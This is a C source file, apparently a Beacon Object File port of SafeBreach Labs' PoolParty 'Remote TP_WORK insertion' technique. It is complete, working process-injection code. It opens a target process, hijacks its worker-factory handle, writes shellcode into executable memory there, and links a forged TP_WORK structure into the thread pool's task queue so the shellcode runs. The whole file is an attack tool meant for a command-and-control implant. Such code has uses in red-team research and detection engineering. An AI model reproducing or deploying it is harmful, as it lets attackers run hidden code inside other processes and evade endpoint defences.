/*
 * Variant_2.c — PoolParty Variant 2: Remote TP_WORK Insertion.
 * C BOF port of SafeBreach Labs' PoolParty (Alon Leviev, BSD 3-Clause).
 *
 * Forges TP_WORK (+ its TP_TASK_CALLBACKS block placed inline after the struct in
 * remote memory so no pointer references local agent heap) and points the target
 * high-priority task queue head at it. Best on active pools (queue drains fast).
 */
#include <windows.h>
#include "PoolPartyBof.h"

WINBASEAPI BOOL WINAPI KERNEL32$ReadProcessMemory(HANDLE hProcess, LPCVOID lpBaseAddress, LPVOID lpBuffer, SIZE_T nSize, SIZE_T *lpNumberOfBytesRead);
WINBASEAPI PTP_WORK WINAPI KERNEL32$CreateThreadpoolWork(PTP_WORK_CALLBACK pfnti, PVOID pv, PTP_CALLBACK_ENVIRON pcbe);
WINBASEAPI void WINAPI KERNEL32$CloseThreadpoolWork(PTP_WORK pw);
WINBASEAPI BOOL WINAPI KERNEL32$CloseHandle(HANDLE hObject);

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    m_dwTargetPid = BeaconDataInt(&parser);
    m_cShellcode = BeaconDataExtract(&parser, &m_szShellcodeSize);
    BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V2 (Remote TP_WORK insertion) pid=%d sc=%dB", m_dwTargetPid, m_szShellcodeSize);

    m_p_hTargetPid = GetTargetProcessHandle();
    if (!m_p_hTargetPid) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	OpenProcess failed"); return; }
    HANDLE hWf = HijackProcessHandle((PWSTR)L"TpWorkerFactory\0", m_p_hTargetPid, WORKER_FACTORY_ALL_ACCESS);
    if (!hWf) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	No TpWorkerFactory handle duplicated"); KERNEL32$CloseHandle(m_p_hTargetPid); return; }

    _NtQueryInformationWorkerFactory q = (_NtQueryInformationWorkerFactory)(GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationWorkerFactory"));
    WORKER_FACTORY_BASIC_INFORMATION wfi;
    memset(&wfi, 0, sizeof(wfi));
    ULONG rl = 0;
    if (!q || q(hWf, (QUERY_WORKERFACTORYINFOCLASS)7, &wfi, sizeof(wfi), &rl) < 0 || !wfi.StartParameter) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	QueryInformationWorkerFactory failed"); KERNEL32$CloseHandle(hWf); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }
    LPVOID targetPool = wfi.StartParameter;

    m_ShellcodeAddress = KERNEL32$VirtualAllocEx(m_p_hTargetPid, NULL, m_szShellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m_ShellcodeAddress) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	Alloc shellcode failed"); KERNEL32$CloseHandle(hWf); KERNEL32$CloseHandle(m_p_hTargetPid); return; }
    if (!WriteShellcode()) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	WriteShellcode failed"); KERNEL32$CloseHandle(hWf); KERNEL32$CloseHandle(m_p_hTargetPid); return; }

    FULL_TP_POOL poolLocal;
    memset(&poolLocal, 0, sizeof(poolLocal));
    SIZE_T nr = 0;
    if (!KERNEL32$ReadProcessMemory(m_p_hTargetPid, targetPool, &poolLocal, sizeof(poolLocal), &nr) || !poolLocal.TaskQueue[TP_CALLBACK_PRIORITY_HIGH]) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	ReadProcessMemory TP_POOL failed"); KERNEL32$CloseHandle(hWf); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }
    unsigned long long remoteTqObj = (unsigned long long)(ULONG_PTR)poolLocal.TaskQueue[TP_CALLBACK_PRIORITY_HIGH];
    unsigned long long queueHeadRemote = remoteTqObj + (unsigned long long)__builtin_offsetof(TPP_QUEUE, Queue);

    PFULL_TP_WORK pTpWork = (PFULL_TP_WORK)KERNEL32$CreateThreadpoolWork((PTP_WORK_CALLBACK)(ULONG_PTR)m_ShellcodeAddress, NULL, NULL);
    if (!pTpWork || !pTpWork->Task.Callbacks) {
        BeaconPrintf(CALLBACK_ERROR, "[INFO] 	CreateThreadpoolWork failed"); KERNEL32$CloseHandle(hWf); KERNEL32$CloseHandle(m_p_hTargetPid); return;
    }

    /* Combined struct block: FULL_TP_WORK followed by its TP_TASK_CALLBACKS */
    unsigned int cbOff = (unsigned int)sizeof(FULL_TP_WORK);
    unsigned int blockSz = cbOff + (unsigned int)sizeof(TP_TASK_CALLBACKS);
    unsigned char *block = (unsigned char *)VirtualAlloc(NULL, blockSz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    memcpy(block, pTpWork, sizeof(FULL_TP_WORK));
    memcpy(block + cbOff, pTpWork->Task.Callbacks, sizeof(TP_TASK_CALLBACKS));
    KERNEL32$CloseThreadpoolWork((PTP_WORK)pTpWork);

    PFULL_TP_WORK wMod = (PFULL_TP_WORK)block;
    wMod->CleanupGroupMember.Pool = (FULL_TP_POOL *)targetPool;
    wMod->Task.Callbacks = (struct _TP_TASK_CALLBACKS *)(block + cbOff); /* placeholder — patched with remote VA below */
    wMod->Task.ListEntry.Flink = (struct _LIST_ENTRY *)(ULONG_PTR)queueHeadRemote;
    wMod->Task.ListEntry.Blink = (struct _LIST_ENTRY *)(ULONG_PTR)queueHeadRemote;
    wMod->WorkState.Exchange = 0x2;
    ((TP_TASK_CALLBACKS *)(block + cbOff))->ExecuteCallback = m_ShellcodeAddress;

    LPVOID remoteWork = KERNEL32$VirtualAllocEx(m_p_hTargetPid, NULL, blockSz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remoteWork) { BeaconPrintf(CALLBACK_ERROR, "[INFO] 	Alloc remote TP_WORK failed"); VirtualFree(block, 0, MEM_RELEASE); KERNEL32$CloseHandle(hWf); KERNEL32$CloseHandle(m_p_hTargetPid); return; }
    wMod->Task.Callbacks = (struct _TP_TASK_CALLBACKS *)((unsigned char *)remoteWork + cbOff);

    SIZE_T nw = 0;
    KERNEL32$WriteProcessMemory(m_p_hTargetPid, remoteWork, block, blockSz, &nw);
    VirtualFree(block, 0, MEM_RELEASE);

    unsigned long long remoteListEntry = (unsigned long long)(ULONG_PTR)remoteWork + (unsigned long long)__builtin_offsetof(FULL_TP_WORK, Task.ListEntry);
    SIZE_T w1 = 0, w2 = 0;
    KERNEL32$WriteProcessMemory(m_p_hTargetPid, (LPVOID)(ULONG_PTR)queueHeadRemote, &remoteListEntry, sizeof(void *), &w1);
    KERNEL32$WriteProcessMemory(m_p_hTargetPid, (LPVOID)(ULONG_PTR)(queueHeadRemote + sizeof(void *)), &remoteListEntry, sizeof(void *), &w2);

    BeaconPrintf(CALLBACK_OUTPUT, "[INFO] 	PoolParty V2 linked forged TP_WORK at remote pool queue (w1=%lu w2=%lu)", (unsigned long)w1, (unsigned long)w2);
    KERNEL32$CloseHandle(hWf);
    KERNEL32$CloseHandle(m_p_hTargetPid);
}
